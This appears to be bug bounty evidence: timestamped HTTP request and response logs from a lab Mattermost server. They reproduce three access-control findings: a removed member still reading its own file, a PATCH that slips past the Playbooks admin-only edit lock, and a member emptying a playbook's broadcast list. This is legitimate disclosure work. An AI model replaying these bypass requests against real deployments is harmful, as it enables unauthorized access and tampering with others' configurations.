run 2026-12-06 by the mattermost lane, our own measurement, not a public source

Three runs on the lab instance `bugcrowd-tawfik-2026.cloud.mattermost.com` (server 12.1.1, Playbooks plugin 2.12.1),
between 01:56 and 02:02 UTC, each with the UTC time on every step. All three are stored packed as
`evidence.tar.gz.b64` in their report folders and are quoted here after decoding, so the date on this capture is the
transcript's own and not a header's: `programmes/mattermost/reports/finding-4-file-after-removal/`,
`.../finding-5-patch-bypasses-admin-only-edit/` and `.../finding-6-broadcast-removal-unchecked/`.

The two playbook runs are the reproductions each report's `repro.sh` makes against a playbook it creates itself with the
lock on or off, which is why their playbook ids differ from the ids in the reports' prose. Each of those two folders also
holds a 4 December capture of the same shape, stored as a single step file under `evidence/` and named as the original in
the report. This capture is the 6 December side only.

File after removal, step 5: the member reads its own upload while it still has the channel.

```
TIME: 2026-12-06T01:56:53Z
REQUEST: GET /api/v4/files/i4qcogfd8tfw3gmqoweo89jp5e (member, before removal)
STATUS: 200
BODY:
binary body kept as own-file-before.png
size=56846 bytes
sha256=1a41a631883b5c17f2807c0dc88bc2230163cfe85fac46a540c178496091bb4f
```

File after removal, step 10: the same account refused another member's file in the same channel.

```
TIME: 2026-12-06T01:56:54Z
REQUEST: GET /api/v4/files/3cenz7pyjt8f3y771bkwnpa4eo (member, after removal)
STATUS: 403
BODY:
```

File after removal, step 12: after the administrator removed the account from the private team, the same own file still answers 200 with its bytes.

```
TIME: 2026-12-06T01:56:54Z
REQUEST: GET /api/v4/files/i4qcogfd8tfw3gmqoweo89jp5e (member, after removal)
STATUS: 200
BODY:
binary body kept as own-file-after.png
size=56846 bytes
sha256=1a41a631883b5c17f2807c0dc88bc2230163cfe85fac46a540c178496091bb4f
```

File after removal, step 11: the metadata read of the same file after removal, also 200.

```
TIME: 2026-12-06T01:56:54Z
REQUEST: GET /api/v4/files/i4qcogfd8tfw3gmqoweo89jp5e/info (member, after removal)
STATUS: 200
BODY:
{"id":"i4qcogfd8tfw3gmqoweo89jp5e","user_id":"9w1xbmwwp3yr8knpbm3s7mbntc","post_id":"bmajxw3qpbbniqq69hzwzx68ie","channel_id":"66o4g8bgxfddxewtpecch9kiic","create_at":1796416488206,"update_at":1796416488206,"delete_at":0,"name":"zz-own-notes.png","extension":"png","size":56846,"mime_type":"image/png","width":1200,"height":600,"has_preview_image":true,"mini_preview":"/9j/2wCEAAMCAgMCAgMDAwMEAwMEBQgFBQQEBQoHBwYIDAoMDAsKCwsNDhIQDQ4RDgsLEBYQERMUFRUVDA8XGBYUGBIUFRQBAwQEBQQFCQUFCRQNCw0UFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFP/AABEIABAAEAMBIgACEQEDEQH/xAGiAAABBQEBAQEBAQAAAAAAAAAAAQIDBAUGBwgJCgsQAAIBAwMCBAMFBQQEAAABfQECAwAEEQUSITFBBhNRYQcicRQygZGhCCNCscEVUtHwJDNicoIJChYXGBkaJSYnKCkqNDU2Nzg5OkNERUZHSElKU1RVVldYWVpjZGVmZ2hpanN0dXZ3eHl6g4SFhoeIiYqSk5SVlpeYmZqio6Slpqeoqaqys7S1tre4ubrCw8TFxsfIycrS09TV1tfY2drh4uPk5ebn6Onq8fLz9PX29/j5+gEAAwEBAQEBAQEBAQAAAAAAAAECAwQFBgcICQoLEQACAQIEBAMEBwUEBAABAncAAQIDEQQFITEGEkFRB2FxEyIygQgUQpGhscEJIzNS8BVictEKFiQ04SXxFxgZGiYnKCkqNTY3ODk6Q0RFRkdISUpTVFVWV1hZWmNkZWZnaGlqc3R1dnd4eXqCg4SFhoeIiYqSk5SVlpeYmZqio6Slpqeoqaqys7S1tre4ubrCw8TFxsfIycrS09TV1tfY2dri4+Tl5ufo6ery8/T19vf4+fr/2gAMAwEAAhEDEQA/AP0hu9T1wXMwj1S0ijR2wraLO525wBuEoyfcD8K6jTWmNnELmeK5uFUCSSBCisfUKSSPpk1mS6DM8zusWk4Zi2XsSW5Pc7+T71o6bYixhKmO2SRjljbQ+Wp9OMnn8aVy3FJXuf/Z","remote_id":"","archived":false}
```

PATCH past the admin-only edit lock, step 5: a plain team member changes the run numbering of a playbook the administrator created with `admin_only_edit=true`.

```
TIME: 2026-12-06T01:59:26Z
REQUEST: PATCH /plugins/playbooks/api/v0/playbooks/8rsdt9ughpdhfch6yhjndwrono {"run_number_prefix":"MEM1"} (member, lock on)
STATUS: 204
```

The same member, same object, one second later: the `PUT` the product documents, refused.

```
TIME: 2026-12-06T01:59:27Z
REQUEST: PUT /plugins/playbooks/api/v0/playbooks/8rsdt9ughpdhfch6yhjndwrono (member, full object, lock on)
STATUS: 403
```

The administrator's read-back after that `PATCH`, and the two fields of its body this row turns on.

```
TIME: 2026-12-06T01:59:26Z
REQUEST: GET /plugins/playbooks/api/v0/playbooks/8rsdt9ughpdhfch6yhjndwrono (admin, after the member's PATCH)
STATUS: 200
"admin_only_edit":true
"run_number_prefix":"MEM1"
```

Broadcast removal, step 9: a plain team member empties a playbook's announcement list.

```
TIME: 2026-12-06T02:02:16Z
REQUEST: PUT /plugins/playbooks/api/v0/playbooks/aucya7seypntu8nc6ioshkt3ur {"broadcast_channel_ids":[]} (member)
STATUS: 200
```

Broadcast removal, step 12: the same member adding a channel they cannot post in, refused - the direction the product does check.

```
TIME: 2026-12-06T02:02:16Z
REQUEST: PUT /plugins/playbooks/api/v0/playbooks/aucya7seypntu8nc6ioshkt3ur {"broadcast_channel_ids":[zz-bc-a]} (member, no create_post there)
STATUS: 403
```

Broadcast removal, step 10: the administrator's read-back after the removal.

```
TIME: 2026-12-06T02:02:16Z
REQUEST: GET /plugins/playbooks/api/v0/playbooks/aucya7seypntu8nc6ioshkt3ur (admin, after the member's PUT)
STATUS: 200
"broadcast_channel_ids":[]
```
